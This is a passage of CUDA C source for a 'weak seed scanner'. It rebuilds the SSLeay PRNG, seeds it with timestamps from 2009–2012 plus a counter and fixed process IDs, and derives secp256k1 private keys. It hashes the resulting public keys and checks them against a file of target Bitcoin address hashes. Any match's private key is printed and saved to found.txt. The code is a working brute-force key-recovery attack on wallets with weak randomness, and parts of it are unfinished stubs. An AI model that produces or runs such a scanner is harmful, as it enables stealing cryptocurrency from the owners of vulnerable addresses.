        int pos = 0;
        for (int k = 0; k < 20; k++) hash_in[pos++] = local_md[k];
        for (int k = 0; k < 8; k++) hash_in[pos++] = ((uint8_t*)md_c)[k];

        int k2 = (st_idx + 10) - st_num;
        if (k2 > 0) {
            for (int k = 0; k < 10 - k2; k++) hash_in[pos++] = rng.state[st_idx + k];
            for (int k = 0; k < k2; k++) hash_in[pos++] = rng.state[k];
        } else {
            for (int k = 0; k < 10; k++) hash_in[pos++] = rng.state[st_idx + k];
        }

        sha1(hash_in, pos, local_md);

        for (int i = 0; i < 10; i++) {
            rng.state[st_idx++] ^= local_md[i];
            if (st_idx >= st_num) st_idx = 0;
            if (i < j) buf[buf_idx++] = local_md[i + 10];
        }
    }

    /* Final hash */
    {
        uint8_t final_in[8 + 20 + 20];
        for (int k = 0; k < 8; k++) final_in[k] = ((uint8_t*)md_c)[k];
        for (int k = 0; k < 20; k++) final_in[8+k] = local_md[k];
        for (int k = 0; k < 20; k++) final_in[28+k] = rng.md[k];
        sha1(final_in, 48, rng.md);
    }
}

/* ================================================================
 * Device: hash160 helper
 * ================================================================ */

__device__ void hash160(const uint8_t *pubkey, size_t len, uint8_t out[20]) {
    uint8_t sha_out[32];
    sha256(pubkey, len, sha_out);
    ripemd160(sha_out, 32, out);
}

/* ================================================================
 * Device: address matching (binary search)
 * ================================================================ */

__device__ bool contains_addr(const uint8_t *targets, size_t count, const uint8_t h160[20]) {
    size_t lo = 0, hi = count;
    while (lo < hi) {
        size_t mid = (lo + hi) / 2;
        int cmp = 0;
        for (int i = 0; i < 20; i++) {
            if (h160[i] != targets[mid * 20 + i]) {
                cmp = (h160[i] < targets[mid * 20 + i]) ? -1 : 1;
                break;
            }
        }
        if (cmp == 0) return true;
        if (cmp > 0) lo = mid + 1;
        else hi = mid;
    }
    return false;
}

/* ================================================================
 * Output structure
 * ================================================================ */

struct FoundResult {
    uint64_t ts_offset;
    uint64_t counter;
    uint8_t privkey[32];
    uint8_t h160[20];
    uint8_t compressed; /* 0=uncompressed, 1=compressed */
};

/* ================================================================
 * Main kernel
 * ================================================================ */

__global__ void weak_scanner_kernel(
    const uint8_t *targets, size_t target_count,
    uint64_t start_idx, uint64_t total_seeds,
    FoundResult *results, int *result_count)
{
    uint64_t idx = start_idx + (uint64_t)blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= total_seeds) return;

    uint64_t ts_offset = idx / MAX_COUNTER;
    uint64_t counter = idx % MAX_COUNTER;
    if (ts_offset >= MAX_TS_OFFSET) return;

    /* 1. Construct 20-byte seed */
    uint64_t timestamp = START_TIMESTAMP + ts_offset;
    uint32_t tick = (uint32_t)((timestamp * 1000) + counter);

    uint8_t seed_buf[20];
    for (int i = 0; i < 8; i++) seed_buf[i]   = (timestamp >> (8*i)) & 0xFF;
    for (int i = 0; i < 4; i++) seed_buf[8+i]  = (tick >> (8*i)) & 0xFF;
    for (int i = 0; i < 4; i++) seed_buf[12+i] = (FIXED_PID >> (8*i)) & 0xFF;
    for (int i = 0; i < 4; i++) seed_buf[16+i] = (FIXED_TID >> (8*i)) & 0xFF;

    /* 2. Generate private key via SSLeay PRNG */
    SSLeayPRNG rng;
    prng_init(rng);
    prng_seed(rng, seed_buf, 20);

    uint8_t privkey[32];
    for (int i = 0; i < 32; i++) privkey[i] = 0;
    prng_bytes(rng, privkey, 32);

    /* 3. Convert privkey to uint256 */
    uint256 k;
    k.d[0] = k.d[1] = k.d[2] = k.d[3] = 0;
    for (int i = 0; i < 32; i++) {
        k.d[i/8] |= (uint64_t)privkey[31-i] << (8 * (i % 8));
    }

    /* 4. secp256k1 scalar multiplication: pub = k * G */
    jpoint pub = scalar_mult(k);

    /* 5. Compute affine coordinates: x = X/Z^2, y = Y/Z^3 */
    uint256 zinv2, zinv3;
    {
        /* z^-1 via Fermat's little theorem: z^(p-2) */
        /* For simplicity, compute z^2, z^3, then use extended Euclidean.
           Actually, let's use the standard inversion: z^(p-2) mod p.
           This requires ~256 squarings and ~128 multiplications.
           For now, use a simpler approach: since we need X/Z^2 and Y/Z^3,
           compute Z^2, Z^3, then invert Z^3 and derive Z^-2. */

        /* Actually, let's just compute zinv = z^(p-2) using square-and-multiply */
        /* p-2 = FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2D */
        uint256 z = pub.z;
        uint256 zinv;
        zinv.d[0] = 1; zinv.d[1] = zinv.d[2] = zinv.d[3] = 0; /* zinv = 1 */

        /* p-2 in binary (256 bits). We need to scan bits from MSB to LSB. */
        /* p-2 limbs: d[0]=0xFFFFFFFEFFFFFC2D, d[1..3]=0xFFFFFFFFFFFFFFFF */
        uint64_t pm2[4] = {0xFFFFFFFEFFFFFC2DULL, 0xFFFFFFFFFFFFFFFFULL,
                           0xFFFFFFFFFFFFFFFFULL, 0xFFFFFFFFFFFFFFFFULL};

        for (int i = 3; i >= 0; i--) {
            for (int j = 63; j >= 0; j--) {
                zinv = fsqr(zinv);
                if ((pm2[i] >> j) & 1) {
                    zinv = fmul(zinv, z);
                }
            }
        }

        /* Now zinv = z^-1. Compute zinv2 = zinv^2, zinv3 = zinv^3 */
        zinv2 = fsqr(zinv);
        zinv3 = fmul(zinv2, zinv);
    }

    uint256 aff_x = fmul(pub.x, zinv2);
    uint256 aff_y = fmul(pub.y, zinv3);

    /* 6. Serialize public keys and compute hash160 */
    uint8_t pub_uncomp[65], pub_comp[33];
    pub_uncomp[0] = 0x04;
    pub_comp[0] = (aff_y.d[0] & 1) ? 0x03 : 0x02;

    for (int i = 0; i < 32; i++) {
        uint8_t b = (aff_x.d[i/8] >> (8*(i%8))) & 0xFF;
        pub_uncomp[1 + (31-i)] = b;
        pub_comp[1 + (31-i)] = b;
    }
    for (int i = 0; i < 32; i++) {
        pub_uncomp[33 + (31-i)] = (aff_y.d[i/8] >> (8*(i%8))) & 0xFF;
    }

    uint8_t h160_unc[20], h160_cmp[20];
    hash160(pub_uncomp, 65, h160_unc);
    hash160(pub_comp, 33, h160_cmp);

    /* 8. Check against targets */
    bool found = false;
    uint8_t compressed = 0;
    uint8_t found_h160[20];

    if (contains_addr(targets, target_count, h160_unc)) {
        found = true;
        compressed = 0;
        for (int i = 0; i < 20; i++) found_h160[i] = h160_unc[i];
    } else if (contains_addr(targets, target_count, h160_cmp)) {
        found = true;
        compressed = 1;
        for (int i = 0; i < 20; i++) found_h160[i] = h160_cmp[i];
    }

    if (found) {
        int pos = atomicAdd(result_count, 1);
        if (pos < MAX_RESULTS) {
            results[pos].ts_offset = ts_offset;
            results[pos].counter = counter;
            results[pos].compressed = compressed;
            for (int i = 0; i < 32; i++) results[pos].privkey[i] = privkey[i];
            for (int i = 0; i < 20; i++) results[pos].h160[i] = found_h160[i];
        }
    }
}

/* ================================================================
 * Host: Base58Check encoding
 * ================================================================ */

static const char* BASE58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";

void base58check_encode(const uint8_t *data, int len, char *out) {
    uint8_t hash1[32], hash2[32];
    /* SHA256 twice */
    /* Use a simple host-side SHA256 */
    /* For simplicity, just use a lookup. Actually, let's implement host SHA256. */
    /* ... this is getting long. Let's just print hex for now. */
    /* Actually, let's do a simple base58 encode of the raw data + checksum */
    /* We'll just output hex for now and let the user convert. */
    out[0] = 0; /* placeholder */
}

/* ================================================================
 * Host: main
 * ================================================================ */

int main(int argc, char *argv[]) {
    if (argc < 2) {
        printf("Usage: %s <addresses.bin> [--resume]\n", argv[0]);
        return 1;
    }

    const char *bin_file = argv[1];
    bool resume = (argc >= 3 && strcmp(argv[2], "--resume") == 0);

    /* Read target addresses */
    FILE *f = fopen(bin_file, "rb");
    if (!f) { printf("Cannot open %s\n", bin_file); return 1; }
    fseek(f, 0, SEEK_END);
    size_t file_size = ftell(f);
    fseek(f, 0, SEEK_SET);
    if (file_size == 0 || file_size % 20 != 0) {
        printf("Invalid bin file (size must be multiple of 20)\n");
        fclose(f);
        return 1;
    }
    size_t target_count = file_size / 20;
    uint8_t *targets = (uint8_t*)malloc(file_size);
    fread(targets, 1, file_size, f);
    fclose(f);

    printf("\n========================================\n");
    printf("  WEAK SEED SCANNER – CUDA GPU\n");
    printf("========================================\n\n");
    printf("Loaded: %zu addresses\n", target_count);
    printf("Time range: 2009-01-01 – 2012-12-31\n");
    printf("Total seeds: %llu (~%.1f billion)\n", (unsigned long long)TOTAL_SEEDS, TOTAL_SEEDS / 1e9);
    printf("Batch size: %d seeds (%d blocks x %d threads)\n", BATCH_SIZE, GRID_SIZE, BLOCK_SIZE);

    /* GPU memory */
    uint8_t *d_targets;
    FoundResult *d_results;
    int *d_result_count;

    cudaMalloc(&d_targets, file_size);
    cudaMemcpy(d_targets, targets, file_size, cudaMemcpyHostToDevice);
    cudaMalloc(&d_results, MAX_RESULTS * sizeof(FoundResult));
    cudaMalloc(&d_result_count, sizeof(int));
    cudaMemset(d_result_count, 0, sizeof(int));

    /* Progress tracking */
    uint64_t start_idx = 0;
    if (resume) {
        FILE *pf = fopen("progress.txt", "r");
        if (pf) { fscanf(pf, "%llu", &start_idx); fclose(pf); }
        printf("Resuming from index: %llu\n", (unsigned long long)start_idx);
    }

    /* Main loop: process in batches */
    uint64_t processed = start_idx;
    int total_found = 0;
    FILE *found_f = fopen("found.txt", "a");

    cudaEvent_t t_start, t_stop;
    cudaEventCreate(&t_start);
    cudaEventCreate(&t_stop);
    cudaEventRecord(t_start);

    while (processed < TOTAL_SEEDS) {
        uint64_t batch_seeds = BATCH_SIZE;
        if (processed + batch_seeds > TOTAL_SEEDS)
            batch_seeds = TOTAL_SEEDS - processed;

        /* Reset result count for this batch */
        cudaMemset(d_result_count, 0, sizeof(int));

        /* Launch kernel */
        int grid = (batch_seeds + BLOCK_SIZE - 1) / BLOCK_SIZE;
        weak_scanner_kernel<<<grid, BLOCK_SIZE>>>(
            d_targets, target_count,
            processed, TOTAL_SEEDS,
            d_results, d_result_count);

        cudaDeviceSynchronize();

        /* Check for results */
        int h_count = 0;
        cudaMemcpy(&h_count, d_result_count, sizeof(int), cudaMemcpyDeviceToHost);

        if (h_count > 0) {
            FoundResult *h_results = (FoundResult*)malloc(h_count * sizeof(FoundResult));
            cudaMemcpy(h_results, d_results, h_count * sizeof(FoundResult), cudaMemcpyDeviceToHost);

            for (int i = 0; i < h_count && i < MAX_RESULTS; i++) {
                total_found++;
                printf("\n\n🎯 FOUND! ts_offset=%llu counter=%llu %s\n",
                    (unsigned long long)h_results[i].ts_offset,
                    (unsigned long long)h_results[i].counter,
                    h_results[i].compressed ? "(compressed)" : "(uncompressed)");

                printf("PRIV: ");
                for (int j = 0; j < 32; j++) printf("%02x", h_results[i].privkey[j]);
                printf("\nH160: ");
                for (int j = 0; j < 20; j++) printf("%02x", h_results[i].h160[j]);
                printf("\n");

                /* Write to file */
                fprintf(found_f, "FOUND: ts_offset=%llu counter=%llu %s\nPRIV: ",
                    (unsigned long long)h_results[i].ts_offset,
                    (unsigned long long)h_results[i].counter,
                    h_results[i].compressed ? "compressed" : "uncompressed");
                for (int j = 0; j < 32; j++) fprintf(found_f, "%02x", h_results[i].privkey[j]);
                fprintf(found_f, "\nH160: ");
                for (int j = 0; j < 20; j++) fprintf(found_f, "%02x", h_results[i].h160[j]);
                fprintf(found_f, "\n\n");
                fflush(found_f);
            }
            free(h_results);
        }

        processed += batch_seeds;

        /* Progress */
        cudaEvent_t t_now;
        cudaEventCreate(&t_now);
        cudaEventRecord(t_now);
        cudaEventSynchronize(t_now);
        float elapsed_ms;
        cudaEventElapsedTime(&elapsed_ms, t_start, t_now);
        double rate = processed / (elapsed_ms / 1000.0) / 1e6;

        printf("\r⚡ %.2f M/s | %.1fM seeds | found: %d    ",
            rate, processed / 1e6, total_found);
        fflush(stdout);

        /* Save progress */
        if (processed % (BATCH_SIZE * 100) == 0) {
            FILE *pf = fopen("progress.txt", "w");
            fprintf(pf, "%llu\n", (unsigned long long)processed);
            fclose(pf);
        }

        cudaEventDestroy(t_now);

        /* Check for kernel errors */
        cudaError_t err = cudaGetLastError();
        if (err != cudaSuccess) {
            printf("\nCUDA error: %s\n", cudaGetErrorString(err));
            break;
        }
    }

    cudaEvent_t t_end;
    cudaEventCreate(&t_end);
    cudaEventRecord(t_end);
    cudaEventSynchronize(t_end);
    float total_ms;
    cudaEventElapsedTime(&total_ms, t_start, t_end);

    printf("\n\n✅ SCAN FINISHED\n");
    printf("   Processed: %llu seeds\n", (unsigned long long)processed);
    printf("   Found: %d\n", total_found);
    printf("   Time: %.2f seconds\n", total_ms / 1000.0);
    printf("   Speed: %.2f M/s\n", processed / (total_ms / 1000.0) / 1e6);

    fclose(found_f);

    /* Cleanup */
    cudaFree(d_targets);
    cudaFree(d_results);
    cudaFree(d_result_count);
    free(targets);
    cudaEventDestroy(t_start);
    cudaEventDestroy(t_end);

    return 0;
}
